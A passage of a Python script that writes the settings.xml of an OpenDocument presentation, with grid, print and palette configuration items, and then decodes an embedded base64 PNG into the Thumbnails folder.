<config:config-item config:name="VisibleAreaTop" config:type="int">-1387\
</config:config-item>\
<config:config-item config:name="VisibleAreaLeft" config:type="int">-419\
</config:config-item>\
<config:config-item config:name="VisibleAreaWidth" config:type="int">28879\
</config:config-item>\
<config:config-item config:name="VisibleAreaHeight" config:type="int">18554\
</config:config-item>\
<config:config-item config:name="GridCoarseWidth" config:type="int">2000\
</config:config-item>\
<config:config-item config:name="GridCoarseHeight" config:type="int">2000\
</config:config-item>\
<config:config-item config:name="GridFineWidth" config:type="int">500\
</config:config-item>\
<config:config-item config:name="GridFineHeight" config:type="int">500\
</config:config-item>\
<config:config-item config:name="GridSnapWidthXNumerator" config:type="int">2000\
</config:config-item>\
<config:config-item config:name="GridSnapWidthXDenominator" config:type="int">4\
</config:config-item>\
<config:config-item config:name="GridSnapWidthYNumerator" config:type="int">2000\
</config:config-item>\
<config:config-item config:name="GridSnapWidthYDenominator" config:type="int">4\
</config:config-item>\
<config:config-item config:name="IsAngleSnapEnabled" config:type="boolean">false\
</config:config-item>\
<config:config-item config:name="SnapAngle" config:type="int">1500\
</config:config-item>\
<config:config-item config:name="ZoomOnPage" config:type="boolean">true\
</config:config-item>\
<config:config-item config:name="AnchoredTextOverflowLegacy" config:type="boolean">false\
</config:config-item>\
</config:config-item-map-entry>\
</config:config-item-map-indexed>\
</config:config-item-set>\
<config:config-item-set config:name="ooo:configuration-settings">\
<config:config-item config:name="ApplyUserData" config:type="boolean">true\
</config:config-item>\
<config:config-item config:name="BitmapTableURL" config:type="string">$(inst)/share/palette%3B$(user)/config/standard.sob\
</config:config-item>\
<config:config-item config:name="CharacterCompressionType" config:type="short">0\
</config:config-item>\
<config:config-item config:name="ColorTableURL" config:type="string">$(inst)/share/palette%3B$(user)/config/standard.soc\
</config:config-item>\
<config:config-item config:name="DashTableURL" config:type="string">$(inst)/share/palette%3B$(user)/config/standard.sod\
</config:config-item>\
<config:config-item config:name="DefaultTabStop" config:type="int">1250\
</config:config-item>\
<config:config-item config:name="EmbedAsianScriptFonts" config:type="boolean">true\
</config:config-item>\
<config:config-item config:name="EmbedComplexScriptFonts" config:type="boolean">true\
</config:config-item>\
<config:config-item config:name="EmbedFonts" config:type="boolean">false\
</config:config-item>\
<config:config-item config:name="EmbedLatinScriptFonts" config:type="boolean">true\
</config:config-item>\
<config:config-item config:name="EmbedOnlyUsedFonts" config:type="boolean">false\
</config:config-item>\
<config:config-item-map-indexed config:name="ForbiddenCharacters">\
<config:config-item-map-entry>\
<config:config-item config:name="Language" config:type="string">es\
</config:config-item>\
<config:config-item config:name="Country" config:type="string">ES\
</config:config-item>\
<config:config-item config:name="Variant" config:type="string"/>\
<config:config-item config:name="BeginLine" config:type="string"/>\
<config:config-item config:name="EndLine" config:type="string"/>\
</config:config-item-map-entry>\
</config:config-item-map-indexed>\
<config:config-item config:name="GradientTableURL" config:type="string">$(inst)/share/palette%3B$(user)/config/standard.sog\
</config:config-item>\
<config:config-item config:name="HandoutsHorizontal" config:type="boolean">true\
</config:config-item>\
<config:config-item config:name="HatchTableURL" config:type="string">$(inst)/share/palette%3B$(user)/config/standard.soh\
</config:config-item>\
<config:config-item config:name="IsKernAsianPunctuation" config:type="boolean">false\
</config:config-item>\
<config:config-item config:name="IsPrintBooklet" config:type="boolean">false\
</config:config-item>\
<config:config-item config:name="IsPrintBookletBack" config:type="boolean">true\
</config:config-item>\
<config:config-item config:name="IsPrintBookletFront" config:type="boolean">true\
</config:config-item>\
<config:config-item config:name="IsPrintDate" config:type="boolean">false\
</config:config-item>\
<config:config-item config:name="IsPrintDrawing" config:type="boolean">true\
</config:config-item>\
<config:config-item config:name="IsPrintFitPage" config:type="boolean">false\
</config:config-item>\
<config:config-item config:name="IsPrintHandout" config:type="boolean">false\
</config:config-item>\
<config:config-item config:name="IsPrintHiddenPages" config:type="boolean">true\
</config:config-item>\
<config:config-item config:name="IsPrintNotes" config:type="boolean">false\
</config:config-item>\
<config:config-item config:name="IsPrintOutline" config:type="boolean">false\
</config:config-item>\
<config:config-item config:name="IsPrintPageName" config:type="boolean">false\
</config:config-item>\
<config:config-item config:name="IsPrintTilePage" config:type="boolean">false\
</config:config-item>\
<config:config-item config:name="IsPrintTime" config:type="boolean">false\
</config:config-item>\
<config:config-item config:name="LineEndTableURL" config:type="string">$(inst)/share/palette%3B$(user)/config/standard.soe\
</config:config-item>\
<config:config-item config:name="LoadReadonly" config:type="boolean">false\
</config:config-item>\
<config:config-item config:name="PageNumberFormat" config:type="int">4\
</config:config-item>\
<config:config-item config:name="ParagraphSummation" config:type="boolean">false\
</config:config-item>\
<config:config-item config:name="PrintQuality" config:type="int">0\
</config:config-item>\
<config:config-item config:name="PrinterIndependentLayout" config:type="string">low-resolution\
</config:config-item>\
<config:config-item config:name="PrinterName" config:type="string">Microsoft Print to PDF\
</config:config-item>\
<config:config-item config:name="PrinterPaperFromSetup" config:type="boolean">false\
</config:config-item>\
<config:config-item config:name="PrinterSetup" config:type="base64Binary">{printer_setup_b64}\
</config:config-item>\
<config:config-item config:name="SaveThumbnail" config:type="boolean">true\
</config:config-item>\
<config:config-item config:name="SaveVersionOnClose" config:type="boolean">false\
</config:config-item>\
<config:config-item config:name="SlidesPerHandout" config:type="short">6\
</config:config-item>\
<config:config-item config:name="UpdateFromTemplate" config:type="boolean">true\
</config:config-item>\
</config:config-item-set>\
</office:settings>\
</office:document-settings>"""

    with open(osp.join(workdir, "settings.xml"), "w") as f:
        f.write(settings_xml)

    # END settings.xml

    # Thumbnails
    thumbnails_dir = osp.join(workdir, "Thumbnails")
    os.mkdir(thumbnails_dir)

    with open(osp.join(thumbnails_dir, "thumbnail.png"), "wb") as f:
        from base64 import decodebytes

        f.write(decodebytes(b"""\
iVBORw0KGgoAAAANSUhEUgAAAQAAAACQCAMAAADQvUWjAAAAHlBMVEUAAABAQECAgIC/v7/g4ODr
6+vz8/P+/v4AAAD///+mt/qhAAADqUlEQVR42u2bi3KrIBCG92Lk/d/4sBcETTxJq8mk4++0dUVE
+Ph3IekslYsfBAAAAAAAAADXOiYoAAq4NoAbFAAA5wFQOb1/tcmXWuV13+UjLkB+DO+SgwSJmDdF
tcmnrWr9IT/9YiRHFBBjJz0NgBbVewDPDpGYcTqu5V8B4JyjemVnTlHUE7cxcNhSyzSuo94oJX99
VNB81s6pAFLqPGr7JNzat1a9yM85DOqtvl0BawBhhi6WHqrf1bzl10x9dq2e9ZWyLOvnKKKIyxoA
9e561Va9A7BHmD6ggNrdLYA2tsFeBquDqmktdXemDsXrJV4qGwD8HMBrI5oOB0EtKxcID+C4twag
ETMDgAwKTXvpMoecqQfBOwDyDEBOgb5fAWUNwIez0l4DwCltSWmPs91HSZWT+P1jAPRFANP5AMyU
BwCi07KEifY+bQrJMh58f9cF/gNAf+QCt7MAaAwtnFNLC3RDEIyo1ABoqiBeq9y7bPeFaR0EN29a
AaABguT1y0HwFAW44/cYsLcMkvtGqEMXL3eX5zKuYTWwqI+8L4ObN40ANJZBayab/dQy+OIhX/0R
43Z1AJdXwIyPw/hOEAqAAgAAAABgB8D8aL2cx8u5lPPMPfuA+XpHsQrABaAA/G8QCgAAuAAUcLED
X4hgIwQFQAFQAFYBKAAAsBWGAhAEoQBshKAAKAAKwCoABQAAtsJQAIIgFICNEBQABUABWAXOO46k
1D7IpvwbChjTan/WMPGY6yR7IM9JVH7fTjBzmCyrzs9igxLJWXUj/qi24ixRT5fOByx7ulbw4Vpm
sd1TV4XhFfliBcSvp3NRES4sSzZbvaqG5VZFOpXmqyPbh3X9gGSipBm1zG9Ty0+l7wUgYjOWAJRz
fqlsDOpT3xk0HpEDOVQKrMraqh3VwPxWBZQFgGfPCUv0N3K+iMUnOY3SEg4lkufM9qsVABHpOYIn
AJjeDYDTBaxEOUOXNCwJwI1WeWGmOwoo3QXcX750I7SkNTJlMmBmCHpos5xj9hy/KM6kwUgUjNRX
Uk+SHxSgkSVv/sT2uFXiP7kRkvKdxxUBYCuMD0MXB4AvRQEAQRAKuDSAAgVAAVAAFAAFYCsMBQAA
XAAKwDIIBUABUAAUAAVgHwAFAABcAArAMggFQAFQABQABVx+HzCVaZ6mW/1zZ96me7OYedsxH7Rx
vLkzWp4RAwAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAK54/AN/NNbpc//lQQAA
AABJRU5ErkJggg=="""))

    # END thumbnails
